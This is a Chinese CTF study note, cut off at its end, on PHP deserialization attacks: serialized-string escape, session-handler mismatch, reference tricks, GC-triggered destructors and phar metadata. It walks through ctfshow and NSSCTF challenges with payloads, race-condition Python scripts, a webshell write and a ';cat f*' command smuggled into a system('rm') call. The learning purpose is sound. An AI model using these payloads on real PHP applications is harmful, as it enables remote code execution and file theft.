![image\.png](图片和附件/image%2052.png)

我们可以看到，假如我们给age里面添加一个"就可以闭合前面的"，这样后面的";\}就不会被反序列化。

![image\.png](图片和附件/image%2015.png)

我们可以看到上图并没有成功的反序列化，原因是因为什么了，s:2:"W"，**这里有问题了** ，**s:16:""** ，这里也有问题了；都是因为长度的问题没有成功的反序列化，filter函数2个字符变一个字符，我们是否可以把;i:1;s:16:""根据某种方法，让其反序列化后数据前面了。

方法就是：我们可以看到;i:1;s:16:""，有12个字符了，而两个p变成一个w，我们是否可以输入12的2倍，让其被替换后还剩下12，12\+12=24，这样长度就满足了，就可以进行反序列化。

```php
<?php
function filter($string){
    $filter = '/pp/i';
    return preg_replace($filter,'W',$string);
}

$username = 'pppppppppppppppppppppppp';
$age = '";i:1;s:2:"10";}';
$user = array($username,$age);
$serializedata = serialize($user);
echo $serializedata."\n";
$r = filter($serializedata);
echo $r."\n";
var_dump(unserialize($r));
```

![image\.png](图片和附件/image%2019.png)

#### web262  \(增加字符\)

```PHP
$umsg = str_replace('fuck', 'loveU', serialize($msg));
```

重点在这里，4个字符变5个字符，典型的字符增多型，

在message\.php发现如下代码：

```PHP
if($msg->token=='admin'){
        echo $flag;
    }
```

当token==admin时才会有flag。

```php
<?php
class message{
    public $from;
    public $msg;
    public $to;
    public $token='admin';
    public function __construct($f,$m,$t){
        $this->from = $f;
        $this->msg = $m;
        $this->to = $t;
    }
}

$f = '1';
$m = '2';
$t = '3';
$msg = new message($f,$m,$t);
echo serialize($msg);
```

正常序列化：

![image\.png](图片和附件/image%2034.png)

我们要注入这部分内容才能得到flag。长度为27，4个字符变5个，所以要输入27个fuck，才能将我们的数据顶出去，我们注入的恶意代码才能成功被反序列化。

```php
<?php
class message{
    public $from;
    public $msg;
    public $to;
    public $token='admin';
    public function __construct($f,$m,$t){
        $this->from = $f;
        $this->msg = $m;
        $this->to = $t;
    }
}

$f = '1';
$m = '2';
$t = 'fuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuck";s:5:"token";s:5:"admin";}';
$msg = new message($f,$m,$t);
echo serialize($msg)."\n";
$umsg = str_replace('fuck', 'loveU', serialize($msg));
var_dump(unserialize($umsg));
```

![image\.png](图片和附件/image%2025.png)

成功被反序列化了，将$t里面的数据输入既可以。

![image\.png](图片和附件/image%2033.png)

![image\.png](图片和附件/image%2036.png)

#### \[安洵杯 2019\]easy\_serialize\_php  \(减少字符\)

```php
<?php
highlight_file(*__FILE__*);
$function = @$_GET['f'];

function filter($img){
    $filter_arr = array('php','flag','php5','php4','fl1g');
    $filter = '/'.implode('|',$filter_arr).'/i';
    // /php|flag|php5|php4|fl1g/i
    return preg_replace($filter,'',$img);
}


if($_SESSION){
    unset($_SESSION); //这里删除$_SESSION 
}

$_SESSION["user"] = 'guest';
$_SESSION['function'] = $function;


extract($_POST);

if(!$function){
    echo 'source_code';
}

if(!$_GET['img_path']){
    $_SESSION['img'] = base64_encode('guest.png');
}else{
    $_SESSION['img'] = sha1(base64_encode($_GET['img_path']));  //这里进行了sha1加密，sha1是单向加密，所以这里我们不能利用，这是我认为的
}
$serialize_info = filter(serialize($_SESSION));

//由于是$function进行比较，我们可以对其进行变量覆盖，这样我们就可以给$_SESSION['function']里面输入恶意序列化信息。
if($function == 'highlight_file'){
    highlight_file('index.php');
}else if($function == 'phpinfo'){
    eval('phpinfo();'); //maybe you can find something in here! 发现了d0g3_f1ag.php
}else if($function == 'show_image'){
    $userinfo = unserialize($serialize_info);
    echo file_get_contents(base64_decode($userinfo['img'])); //我们可以看到最后只利用了img里面的内容
}
```

payload:

```php
<?php
highlight_file(*__FILE__*);
$function = @$_GET['f'];

function filter($img){
    $filter_arr = array('php','flag','php5','php4','fl1g');
    $filter = '/'.implode('|',$filter_arr).'/i';
    echo $filter;
    return preg_replace($filter,'',$img);
}


if($_SESSION){
    unset($_SESSION);
}

$_SESSION["user"] = 'guest';
$_SESSION['function'] = $function;

extract($_POST);

if(!$function){
    echo 'source_code';
}

if(!$_GET['img_path']){
    $_SESSION['img'] = base64_encode('php://filter/conver.base64-encode/resource=d0g3_f1ag.php');
}else{
    $_SESSION['img'] = sha1(base64_encode($_GET['img_path']));  //
}
var_dump($_SESSION);
echo serialize($_SESSION);
$serialize_info = filter(serialize($_SESSION));
echo $serialize_info;

if($function == 'highlight_file'){
    highlight_file('index.php');
}else if($function == 'phpinfo'){
    eval('phpinfo();'); //maybe you can find something in here!
}else if($function == 'show_image'){
    $userinfo = unserialize($serialize_info);
    var_dump($userinfo);
    echo file_get_contents(base64_decode($userinfo['img']));
}
```

![image\.png](图片和附件/image%2054.png)

```PHP
a:3:{s:4:"user";s:5:"guest";s:8:"function";N;s:3:"img";s:80:"cGhwOi8vZmlsdGVyL2NvbnZlci5iYXNlNjQtZW5jb2RlL3Jlc291cmNlPS9kMGczX2ZsbGxsbGxhZw==";}
```

`;s:3:"img";s:80:"cGhwOi8vZmlsdGVyL2NvbnZlci5iYXNlNjQtZW5jb2RlL3Jlc291cmNlPS9kMGczX2ZsbGxsbGxhZw==";}` 这些内容是我们要输入的恶意代码。

我们将其放在\_SESSION\[function\]里面；为什么不放在\_SESSION\[img\]里面了，即使我们覆盖了，后面还会被覆盖。

```PHP
function=show_image&_SESSION[function]=;s:3:"img";s:80:"cGhwOi8vZmlsdGVyL2NvbnZlci5iYXNlNjQtZW5jb2RlL3Jlc291cmNlPS9kMGczX2ZsbGxsbGxhZw==";}
```

![image\.png](图片和附件/image%2026.png)

我们可以看到没有user的内容，说明user因为\_SESSION\[function\]的覆盖也被覆盖掉。

我们还要给前面加\_SESSION\[user\]。

```PHP
function=show_image&_SESSION[user]=1&_SESSION[function]=";s:3:"img";s:80:"cGhwOi8vZmlsdGVyL2NvbnZlci5iYXNlNjQtZW5jb2RlL3Jlc291cmNlPS9kMGczX2ZsbGxsbGxhZw==";}
```

```json
a:3:{s:4:"user";s:1:"1";s:8:"function";s:101:"";s:3:"img";s:80:"cGhwOi8vZmlsdGVyL2NvbnZlci5iYXNlNjQtZW5jb2RlL3Jlc291cmNlPS9kMGczX2ZsbGxsbGxhZw==";}";s:3:"img";s:80:"cGhwOi8vZmlsdGVyL2NvbnZlci5iYXNlNjQtZW5jb2RlL3Jlc291cmNlPS9kMGczX2ZsbGxsbGxhZw==";}
```

`;s:8:"function";s:101:""`长度为24，3个字符变成0个字符，所以我们要输入'phpphpphpphpphpphpphpphp'。

```PHP
function=show_image&_SESSION[user]=phpphpphpphpphpphpphpphp&_SESSION[function]=";s:3:"img";s:80:"cGhwOi8vZmlsdGVyL2NvbnZlci5iYXNlNjQtZW5jb2RlL3Jlc291cmNlPS9kMGczX2ZsbGxsbGxhZw==";}
```

```json
a:3:{s:4:"user";s:24:"";s:8:"function";s:101:"";s:3:"img";s:80:"cGhwOi8vZmlsdGVyL2NvbnZlci5iYXNlNjQtZW5jb2RlL3Jlc291cmNlPS9kMGczX2ZsbGxsbGxhZw==";}";s:3:"img";s:80:"cGhwOi8vZmlsdGVyL2NvbnZlci5iYXNlNjQtZW5jb2RlL3Jlc291cmNlPS9kMGczX2ZsbGxsbGxhZw==";}
```

![屏幕截图 2025\-05\-16 113353\.png](图片和附件/屏幕截图%202025-05-16%20113353.png)

我们可以看到还是反序列化失败了，为啥了。

```PHP
a:3:{s:4:"user";s:24:"";s:8:"function";s:101:"";s:3:"img";s:80:"cGhwOi8vZmlsdGVyL2NvbnZlci5iYXNlNjQtZW5jb2RlL3Jlc291cmNlPS9kMGczX2ZsbGxsbGxhZw==";}
```

a:3 表示里面有3个元素了，其实真正只有两个，所以我们还要给里面添加1个元素了。比如：;s:8:"function";N 并不是随便加的，要符合序列化规则了。

```sql
function=show_image&_SESSION[user]=phpphpphpphpphpphpphpphp&_SESSION[function]=";s:8:"function";N;s:3:"img";s:80:"cGhwOi8vZmlsdGVyL2NvbnZlci5iYXNlNjQtZW5jb2RlL3Jlc291cmNlPS9kMGczX2ZsbGxsbGxhZw==";}
```

![image\.png](图片和附件/image%2060.png)

这样我们在本地就复现成功了，直接用payload打远程就可以得到flag。

#### \[GHCTF 2025\] Escape！

https://21346asz\.github\.io/CTFwp/GHCTF\-2025/\#Escape%EF%BC%81

### SESSION反序列化

php中session的默认配置：

```PHP
session.save_handler = files //默认是以文件的形式储存
session.save_path= "/tmp" //在Linux系统中session文件默认是储存再/tmp路径
session.serialize_handler = php //默认的序列化引擎为php
session.auto_start = 0 //默认情况下是不开启sess_start()
session文件名默认是：sess_ + PHPSESSID的值
```

php为序列化引擎时

```PHP
<?php
ini_set('session.serialize_handler','php');
session_start();
$_SESSION['name']=$_GET['name'];
//name|s:4:"wArn";
//键名 + | +  序列化内容
```

php\_binary为序列化引擎时

```PHP
<?php
ini_set('session.serialize_handler','php_binary');
session_start();
$_SESSION['name']=$_GET['name'];
//不可见字符+names:4:"wArn";
//键名的长度对应的ASCII字符+键名+序列化内容
```

php\_serialize为序列化引擎时

```PHP
<?php
ini_set('session.serialize_handler','php_serialize');
session_start();
$_SESSION['name']=$_GET['name'];
//a:1:{s:4:"name";s:4:"wArn";}
//经过serialize()函数序列化处理的数组
```

**session\_start\(\)的作用：**

当会话自动开始或者通过session\_start\(\)手动开始的时候，PHP内部会依据客户端传来的PHPSESSID来获取现有的对应的会话数据\(即session文件\)，php会自动反序列化session文件的内容（非常重要），并将之填充到$\_SESSION超全局变量中，如果不存在对应的会话数据，则创建名为sess\_PHPSESSID的文件。如果客户端未发送PHPSESSID，则创建一个由sess\_\+32个字母组成的PHPSESSID,并返回set\-cookie。

**SESSION反序列化漏洞产生的原因：**

PHP本身关于Session的实现是没有问题的，危害在于程序员对Session使用不当，比如：使用不同的处理引擎来处理session文件。

#### $\_SESSION变量赋值

temporary4\.php

```PHP
<?php
ini_set('session.serialize_handler','php_serialize');
session_start();
$_SESSION['name'] = $_GET['name'];
var_dump($_SESSION);
```

我们输入\|123

session文件里面的内容为：

```PHP
a:1:{s:4:"name";s:4:"|123";}
```

我们接着访问tempoyary3\.php

```PHP
<?php
ini_set('sesson.serialize_handler','php');
class A{
    public $name;
    public function __construct(){
        $this->name='gk';
    }
    public function __destruct(){
        echo $this->name;
    }
}
//echo serialize(new A());
session_start();
var_dump($_SESSION);
```

![image\.png](图片和附件/image%205.png)

出现这个现象，说明序列化内容格式不正确，session文件被销毁了。

对于php序列化引擎来说`a:1:{s:4:"name";s:4:"|123";}`确实不是一个正确的序列化格式内容。

```PHP
<?php
ini_set('sesson.serialize_handler','php');
class A{
    public $name;
    public function __construct(){
        $this->name='test';
    }
    public function __destruct(){
        echo $this->name."\n";
    }
}
echo serialize(new A());
//session_start();
//var_dump($_SESSION);
```

```PHP
test
O:1:"A":1:{s:4:"name";s:4:"test";}
```

如果我们给name输入\|O:1:"A":1:\{s:4:"name";s:4:"test";\}。

```PHP
a:1:{s:4:"name";s:35:"|O:1:"A":1:{s:4:"name";s:4:"test";}";}
// a:1:{s:4:"name";s:35:" 是键名
// O:1:"A":1:{s:4:"name";s:4:"test";} 序列化的内容
```

![image\.png](图片和附件/image%204.png)

我们可以看到name变为了test，我们注入恶意序列化信息成功。

当对session进行赋值的时候，我们可以利用此方法，那如果代码中不存在对$\_SESSION变量赋值的情况下又该如何利用了

#### 没有$\_SESSION变量赋值

```PHP
<?php
//A webshell is wait for you
ini_set('session.serialize_handler', 'php');
session_start();
class OowoO {
    public $mdzz;
    function __construct() {
        $this->mdzz = 'phpinfo();';
    }

    function __destruct() {
        eval($this->mdzz);
    }
}
if(isset($_GET['phpinfo'])) {
    $m = new OowoO();  //实例化后不仅会调用__construct，在销毁的时候还会调用__construct
}
else {
    highlight_string(file_get_contents(*__FILE__*));
}
```

我们就以这个代码为例子，这个是本地，需要注意的是php\.ini的session\.serialize\_handler要被修改成php\_serialize。

```PHP
?phpinfo=1 //随便输入的内容
```

![屏幕截图 2025\-05\-17 132922\.png](图片和附件/屏幕截图%202025-05-17%20132922.png)

收集到三个信息：session\.serialize\_handler 当前文件的php引擎配置为php引擎，但是全局性的php引擎配置为php\_serialize。session\.upload\_progress\.cleanup和session\.upload\_progress\.enabled都是开启的；session\.upload\_progress\.enabled开启

session\.upload\_progress\.enabled开启的情况下，在一个上传处理中，post请求的键的名字与session\.upload\_progress\.name的值相同，php会在$\_SESSION中添加一组数据，索引是session\.upload\_progress\.prefix的值与post请求该键的值拼接起来，写入到sess\_临时文件里面。

session\.upload\_progress\.cleanup，在上传完成后会删除sess\_临时文件里面的内容。

此题的漏洞在于，序列化与反序列化使用的php引擎不一样而导致我们可以给里面写入恶意序列化数据进行命令执行。

```PHP
<?php
class OowoO {
    public $mdzz;
    function __construct() {
        $this->mdzz = 'system(\'dir\');';
    }

    function __destruct() {
        eval($this->mdzz);
    }
}
echo serialize(new OowoO());
//O:5:"OowoO":1:{s:4:"mdzz";s:14:"system('dir');";}
```

```Python
import requests
import threading

url = 'http://127.0.0.1/temporary4.php'
cookies = {'PHPSESSID':'123'}
data = {'PHP_SESSION_UPLOAD_PROGRESS':'|O:5:"OowoO":1:{s:4:"mdzz";s:14:"system(\'dir\');";}'}
def write():
    while True:
        res = requests.post(url,data=data,cookies=cookies,files={'file':'file'})
def read():
    while True:
        res = requests.get(url,cookies=cookies)
        print(res.text)
for i in range(2):
    t = [threading.Thread(target=write),threading.Thread(target=read)]
    for j in t:
        j.start()
```

![image\.png](图片和附件/image%207.png)

#### web263

目录扫描发现www\.zip。

```PHP
error_reporting(0);
session_start();
//超过5次禁止登陆
if(isset($_SESSION['limit'])){
    $_SESSION['limti']>5?die("登陆失败次数超过限制"):$_SESSION['limit']=base64_decode($_COOKIE['limit']); 
    // 我们可以给session赋值，所以这个属于session赋值的反序列化漏洞。
    $_COOKIE['limit'] = base64_encode(base64_decode($_COOKIE['limit']) +1);
}else{
     setcookie("limit",base64_encode('1'));
     $_SESSION['limit']= 1;
}
```

在inc/inc\.php里面发现：

```PHP
class User{
    public $username;
    public $password;
    public $status;
    function __construct($username,$password){
        $this->username = $username;
        $this->password = $password;
    }
    function setStatus($s){
        $this->status=$s;
    }
    function __destruct(){
        file_put_contents("log-".$this->username, "使用".$this->password."登陆".($this->status?"成功":"失败")."----".date_create()->format('Y-m-d H:i:s'));
    }
}
```

inc/inc\.php里面发现了这个：`ini_set('session.serialize_handler', 'php');`猜测默认反序列化引擎就是：php\_serialize。

check\.php包含了这个文件。当我们通过session注入序列化恶意代码后，发现inc/inc\.php里面有session\_start函数，此函数会进行反序列化，反序列化我们的恶意序列化代码，然后执行。

```PHP
<?php
class User
{
    public $username = 'shell1.php';
    public $password = '<?=`cat f*`;?>';
    public $status = true;
}
$user = new User();
$serdata = serialize($user);
//echo $serdata;
echo base64_encode('|'.$serdata);
//执行结果：fE86NDoiVXNlciI6Mzp7czo4OiJ1c2VybmFtZSI7czoxMDoic2hlbGwxLnBocCI7czo4OiJwYXNzd29yZCI7czoxNDoiPD89YGNhdCBmKmA7Pz4iO3M6Njoic3RhdHVzIjtiOjE7fQ==
```

先通过index\.php进行写入，check\.php进行执行，然后访问log\-shell1\.php，无法写入木马，可能进行了过滤。

![image\.png](图片和附件/image%2061.png)

### 指针引用

r表示对象引用，R1的表示指针引用，在PHP中，标准类型数据是值传递的，而符合类型数据\(对象和数组\)是引用传递的，复合类型的引用传递和用\&符号明确指定的引用传递是有区别的，前者的引用传递是对象引用，而后者的引用是指针引用。

```PHP
<?php
class A{
    public $name;
}
$a = new A;
$a->name = $a;
echo serialize($a)."\n";  //O:1:"A":1:{s:4:"name";r:1;}
$b = new A;
$b->name = &$b;
echo serialize($b);  //O:1:"A":1:{s:4:"name";R:1;}
```

```PHP
<?php
class A{
    public $name;
}
$a = new A;
$a->name = $a;
$a->name = '1';
echo serialize($a)."\n"; // O:1:"A":1:{s:4:"name";s:1:"1";}
$b = new A;
$b->name = &$b;
$b->name = '2';
echo serialize($b); // s:1:"2";
```

我们可以看到指针引用，修改了$b\-\>name属性的值，相当于修改了$b的值。

因为属性name的值与$b指向同一个地址。

#### web265

```PHP
error_reporting(0);
include('flag.php');
highlight_file(__FILE__);
class ctfshowAdmin{
    public $token;
    public $password;

    public function __construct($t,$p){
        $this->token=$t;
        $this->password = $p;
    }
    public function login(){
        return $this->token===$this->password;
    }
}

$ctfshow = unserialize($_GET['ctfshow']);
$ctfshow->token=md5(mt_rand());

if($ctfshow->login()){
    echo $flag;
}
```

假如利用指针引用，将$token改为\&$password，那么即使修改了token，password也会被修改。

```PHP
<?php
class ctfshowAdmin{
    public $token;
    public $password;

}
$ctf = new CtfshowAdmin();
$ctf->token=&$ctf->password;
echo serialize($ctf);
// O:12:"ctfshowAdmin":2:{s:5:"token";N;s:8:"password";R:2;}
```

![image\.png](图片和附件/image%2047.png)

#### \[第五空间 2021\]pklovecloud

```PHP
<?php  
include 'flag.php';
class pkshow 
{  
    function echo_name()     
    {          
        return "Pk very safe^.^";      
    }  
} 

class acp 
{   
    protected $cinder;  
    public $neutron;
    public $nova;
    function __construct() 
    {      
        $this->cinder = new pkshow; //2.这里等于 new ace 
    }  
    function __toString()      
    {          
        if (isset($this->cinder))  
            return $this->cinder->echo_name();  //3. 触发ace 里面的echo_name方法
    }  
}  

class ace
{    
    public $filename;     
    public $openstack;
    public $docker; 
    function echo_name()      
    {   
        $this->openstack = unserialize($this->docker);
        $this->openstack->neutron = $heat;
        if($this->openstack->neutron === $this->openstack->nova) //这里可以利用指针。
        {
        $file = "./{$this->filename}";
            if (file_get_contents($file))         
            {              
                return file_get_contents($file); // 1.漏洞位置
            }  
            else 
            { 
                return "keystone lost~"; 
            }    
        }
    }  
}  

if (isset($_GET['pks']))  
{
    $logData = unserialize($_GET['pks']);
    echo $logData;  // 4.这里触发 __tostring
} 
else 
{ 
    highlight_file(__file__); 
}
```

我们先给ace\-\>docker赋值，这里可以利用指针引用的特性，即使修改了内容，两个还是相等的。

```PHP
class acp 
{   
    public $neutron;
    public $nova;
    function __construct() 
    {      
        $this->neutron = &$this->nova;  
    }  
}
echo serialize(new acp);
// O:3:"acp":2:{s:7:"neutron";N;s:4:"nova";R:2;}
```

```PHP
<?php
class acp
{
    protected $cinder;
    public $neutron;
    public $nova;
    function __construct()
    {
        $this->cinder = new ace;
    }

}
class ace
{
    public $filename='flag.php';
    public $openstack;
    public $docker='O:3:"acp":2:{s:7:"neutron";N;s:4:"nova";R:2;}';
}
echo urlencode(serialize(new acp()));
```

![image\.png](图片和附件/image%2032.png)

将filename更改，进行目录穿越，访问\.\./\.\./\.\./nssctfasdasdflag。即可

### GC回收机制

在PHP中，使用`引用计数`和`回收周期`来自动管理内存对象的，当一个变量被设置为NULL，或者没有任何指针指向时，它就会变成垃圾，被`GC`机制自动回收掉；它会自动触发`__destruct`方法，而这也就是我们绕过抛出异常的关键点。

**引用计数**：

每个PHP变量存在一个叫zval的变量容器，zval变量容器，包含：变量的类型和值，还包括两个字节的额外信息。`is_ref`是一个bool值，用来标识这个变量是否是属于引用集合。refount用于表示指向这个zval变量容器的变量个数。

当变量使用\&进行了变量的引用，那么refcount的值就会加1。在这个容器中，有多少个变量用了相同的变量值，refcount的值就是多少。

```PHP
<?php
$a="new string";
xdebug_debug_zval('a');
```

![image\.png](图片和附件/image%2020.png)

a变量的zval容器中，没有引用，所以is\_ref为0，并没有指向zval容器的变量，故默认为1。

```PHP
<?php
$a="new string";
$b =&$a;
xdebug_debug_zval('a');
```

![image\.png](图片和附件/image%2029.png)

当b引用a时，refcount加1，is\_ref变为了true。

变量容器在refcount变成0时就被销毁，当函数执行结束或者对变量调用unset\(\)函数，refcount就减少1。

```PHP
<?php
$a="new string";
$b = &$a;
$c = &$a;
xdebug_debug_zval('a');
unset($b,$c);
xdebug_debug_zval('a');
```

![image\.png](图片和附件/image%2030.png)

为啥最后一个is\_ref不为0，而为1了，当$b = \&$a时，$a的zval容器就被指定为引用集合，即使删除了$b和$c，其还是一个引用集合。

```PHP
<?php
highlight_file(__FILE__); 
error_reporting(0); 
class test{ 
    public $num; 
    public function __construct($num) {
        $this->num = $num; echo $this->num."__construct"."</br>"; 
    }
    public function __destruct(){
        echo $this->num."__destruct()"."</br>"; 
    }
    }
$a = new test(1); 
$b = new test(2); 
$c = new test(3);
?>
```

![image\.png](图片和附件/image%2035.png)

可以看到，在正常情况下，销毁方法都是最后执行的。

```PHP
<?php
highlight_file(*__FILE__*);
error_reporting(0);
class test{
    public $num;
    public function __construct($num) {
        $this->num = $num; echo $this->num."__construct"."</br>";
    }
    public function __destruct(){
        echo $this->num."__destruct()"."</br>";
    }
    }
$a = new test(1);
unset($a);
$b = new test(2);
$c = new test(3);
```

![image\.png](图片和附件/image%2064.png)

我们可以主动触发，让其销毁。

当对象被我们设置为null时，也会触发destruct方法。

```PHP
<?php
show_source(__FILE__);
$flag = "flag";
class B {
  function __destruct() {
    global $flag;
    echo $flag;
  }
}
$a = unserialize($_GET['1']);
throw new Exception('die');
```

```PHP
<?php
show_source(*__FILE__*);

class B {
    function __destruct() {
        global $flag;
        echo $flag;
    }
}
$a=array(new B,0);

echo serialize($a);
```

![image\.png](图片和附件/image%2024.png)

#### web266

```PHP
highlight_file(__FILE__);

include('flag.php');
$cs = file_get_contents('php://input');


class ctfshow{
    public $username='xxxxxx';
    public $password='xxxxxx';
    public function __construct($u,$p){
        $this->username=$u;
        $this->password=$p;
    }
    public function login(){
        return $this->username===$this->password;
    }
    public function __toString(){
        return $this->username;
    }
    public function __destruct(){
        global $flag;
        echo $flag;
    }
}
//我们可以看到类名为ctfshow,序列化后肯定是有ctfshow的,有ctfshow肯定会触发错误,代码并没有正常的执行完
//不会触发__destruct,我们是否在没执行完之前触发__destruct方法了。
$ctfshowo=@unserialize($cs);
if(preg_match('/ctfshow/', $cs)){
    throw new Exception("Error $ctfshowo",1);
}
```

我们的核心是为了触发\_\_destruct\(\)方法。当对象被我们设置为NULL时，就会触发\_\_destruct方法\(\)。

这里只能使用burpsuite传参，hackbar的post必须要传入a=b的形式才可以。

```PHP
<?php
class ctfshow{
    public $username='xxxxxx';
    public $password='xxxxxx';
}
$a = array(new ctfshow(),0);
echo serialize($a);
//a:2:{i:0;O:7:"ctfshow":2:{s:8:"username";s:6:"xxxxxx";s:8:"password";s:6:"xxxxxx";}i:1;i:0;}
//将后面的所以i:1改为i:0
//a:2:{i:0;O:7:"ctfshow":2:{s:8:"username";s:6:"xxxxxx";s:8:"password";s:6:"xxxxxx";}i:0;i:0;}
```

![image\.png](图片和附件/image%209.png)

### phar反序列化漏洞

`phar://`伪协议，它允许开发者像操作普通文件系统一样访问Phar归档中的内容。

```PHP
phar://压缩包/内部文件
//访问phar归档中的文件
$content = file_get_contents("phar:///path/to/archive.phar/file.txt");
//包含phar中的php文件
include 'phar:///path/to/archive.phar/somefile.php';
```

phar文件结构：

```Plain Text
stub phar文件标志的格式为xxx<?php xxx; __HALT_COMPILER();?>，前面的内容不做限制，必须以__HALT_COMPILER();?>来结尾，否则phar扩展无法识别这个文件为phar文件。

manifest phar文件本质上是一种压缩文件，其中每个被压缩文件的权限、属性等信息都放在这部分。这部分还会以序列化的形式存储用户自定义的meta-data,这是漏洞利用最核心的地方。

content 压缩的文件内容。

signature 签名，放在末尾。
```

生成一个phar文件：

**注意** ：这里将php\.ini里面的phar\.readonly必须设置为Off。

```PHP
<?php
class TestObject {
}
@unlink("phar.phar"); //防止旧文件内容残留
$phar = new Phar("phar.phar"); //在创建一个Phar对象时，必须以.phar结尾
$phar->startBuffering(); //调用此函数后，所有对Phar归档文件的修改不会立即写入磁盘，而是被缓冲在内存中，与stopBuffering()搭配使用。
$phar->setStub("<?php __HALT_COMPILER(); ?>"); //设置文件开头
$o = new TestObject();
$phar->setMetadata($o); //将自定义的类写入到manifest中
$phar->addFromString("test.txt","test"); //添加要压缩的文件
$phar->stopBuffering(); //进行签名
```

![image\.png](图片和附件/image%2023.png)

我们可以看到写入manifest的内容，被序列化了。

php在解析这个phar文件的时候还会对manifest的内容进行反序列化；也就是metadata参数。

![image\.png](图片和附件/image%2041.png)

漏洞利用条件

- phar文件要能够上传到服务器端。

- 要有可用的魔术方法作为"跳板"。

- 文件操作的参数可控，且`:` 、`/`、`phar`等特殊字符没有被过滤。

受影响的文件操作函数

一般函数源码里面有php\_stream\_open\_wrapper\_ex，就可以进行phar反序列化。

##### 当限制了phar不能出现在代码开头

```PHP
compress.bzip://phar://phar文件路径
compress.bzip2://phar://phar文件路径
compress.zlib://phar://phar文件路径
php://filter/resource=phar://phar文件路径
// php://filter/read=convert.base64-encode/resource=phar://phar文件路径
```

##### 如何绕过\_\_HALT\_COMPILER的检测

```PHP
if (preg_match("/__HALE_COMPILER/i",$Phar)){
    die()
}
```

1. 将Phar文件的内容写到压缩包注释中，压缩为zip文件。

```PHP
<?php
class A{
    public function __destruct(){
        echo "被调用";
    }
}
$a = serialize(new A());
$zip = new ZipArchive();
$res = $zip -> open('test.zip',ZipArchive::*CREATE*);
$zip -> addFromString('test.txt','test');
$zip -> setArchiveComment($a);
$zip ->close();
```

```PHP
<?php
class A{
    public function __destruct(){
        echo "被调用";
    }
}
file_get_contents('phar://./test.zip');
```

![image\.png](图片和附件/image%2022.png)

2. 将生成的phar文件进行gzip压缩。即使被压缩了同样可以被反序列化。

```PHP
gzip test.phar
```

3. bzip2、tar也可以

##### 修改phar文件的方法：

phar文件在生成的过程中，都进行了签名。下图就是phar文件的签名格式：

![屏幕截图 2025\-05\-25 173830\.png](图片和附件/屏幕截图%202025-05-25%20173830.png)

我们就以sha1为例子：

```Python
from hashlib import sha1

with open('./web.phar','rb') as file:
    f = file.read()
s = f[:-28]  #读取phar文件内容
s = s.replace(b'3:{',b'4:{')  #修改了文件内容
h = f[-8:]  #读取签名方式以及GBMB
newf = s + sha1(s).digest() + h  #进行签名
with open('./3.phar','wb') as file:
    file.write(newf)
```

#### web276

```PHP
class filter{
    public $filename;
    public $filecontent;
    public $evilfile=false;
    public $admin = false;

    public function __construct($f,$fn){
        $this->filename=$f;
        $this->filecontent=$fn;
    }
    public function checkevil(){
        if(preg_match('/php|\.\./i', $this->filename)){
            $this->evilfile=true; //不能有php后缀，禁止目录穿越
        }
        if(preg_match('/flag/i', $this->filecontent)){
            $this->evilfile=true; //内容里面不能出现flag
        }
        return $this->evilfile;
    }
    public function __destruct(){
        if($this->evilfile && $this->admin){
        //evilfile和admin必须为True,才会进行命令执行
            system('rm '.$this->filename); //漏洞点
        }
    }
}

if(isset($_GET['fn'])){
    $content = file_get_contents('php://input');
    $f = new filter($_GET['fn'],$content); 
    if($f->checkevil()===false){
        file_put_contents($_GET['fn'], $content);  //文件上传点+phar漏洞点
        copy($_GET['fn'],md5(mt_rand()).'.txt');
        unlink($_SERVER['DOCUMENT_ROOT'].'/'.$_GET['fn']); //删除当前目录的文件，在这里要条件竞争。
        echo 'work done';
    }
    
}else{
    echo 'where is flag?';
}
```

上面我们已经进行了代码审计，思路就是，先进行文件上传，再通过phar://\+file\_put\_contents进行反序列化。

```PHP
<?php
class filter
{
    public $filename = ';cat f*';
    public $filecontent;
    public $evilfile = true;
    public $admin = true;
}
$filter = new filter();
unlink('web276.phar');
$phar = new Phar('web276.phar');
$phar->startBuffering();
$phar->setStub('<?php __HALT_COMPILER();?>');
$phar->setMetadata($filter);
$phar->addFromString("test.txt","test");
$phar->stopBuffering();
```

```Python
import requests
import threading

def upload(url):
    while True:
        with open('web276.phar','rb') as f:
            content = f.read()
            res = requests.post(url+'?fn=web276.phar',data=content)  #文件上传
            print('---upload已经执行---')

def read_file(url):
    while True:
        res = requests.post(url+'?fn=phar://web276.phar/',data=b'1')   #进行反序列化
        print(res.text)
        print('---read_file已经执行---')

if __name__ == '__main__':
    url1 = 'http://0c85801b-154f-4f28-926f-24bdbc22cb73.challenge.ctf.show/'
    for i in range(10):
        t = [threading.Thread(target=upload,args=(url1,)),threading.Thread(target=read_file,args=(url1,))]
        #在这里学习了一个新形式，要把参数与函数分开。
        for i in t:
            i.start()
```

#### \[NSSRound\#4 SWPU\]1zweb

先进行目录扫描

![image\.png](图片和附件/image%2011.png)

只扫描出来一个文件upload\.php。

```PHP
dirsearch -u http://node4.anna.nssctf.cn:28420/ --log ./1.log  
cat 1.log|grep '200 -'   
```

![image\.png](图片和附件/image%2037.png)

发现index\.php和upload\.php

index\.php文件：

```PHP
<?php
class LoveNss{
    public $ljt;
    public $dky;
    public $cmd;
    public function __construct(){
        $this->ljt="ljt";
        $this->dky="dky";
        phpinfo();
    }
    public function __destruct(){
        if($this->ljt==="Misc"&&$this->dky==="Re")
            eval($this->cmd); // shell在这里
    }
    public function __wakeup(){
    // 调用unserialize函数时，会调用__wakeup方法。
        $this->ljt="Re";
        $this->dky="Misc";
    }
}
$file=$_POST['file'];
if(isset($_POST['file'])){
    echo file_get_contents($file);
}
```

即使我们更改了$this\-\>ljt=Misc和$this\-\>dky=Re，在反序列化的过程中还是会调用\_\_wakeup方法，更改我们所修改的内容。所以我们要想一个办法绕过\_\_wakeup方法。

upload\.php文件：

```PHP
<?php
if ($_FILES["file"]["error"] > 0){
    echo "上传异常";
}
else{
    $allowedExts = array("gif", "jpeg", "jpg", "png");
    $temp = explode(".", $_FILES["file"]["name"]);
    $extension = end($temp);
    if (($_FILES["file"]["size"] && in_array($extension, $allowedExts))){
        $content=file_get_contents($_FILES["file"]["tmp_name"]);
        $pos = strpos($content, "__HALT_COMPILER();");  //检测__HALT_COMPILER(),我们可以通过gzip或zip压缩
        if(gettype($pos)==="integer"){
            echo "ltj一眼就发现了phar"; 
        }else{
            if (file_exists("./upload/" . $_FILES["file"]["name"])){
                echo $_FILES["file"]["name"] . " 文件已经存在";
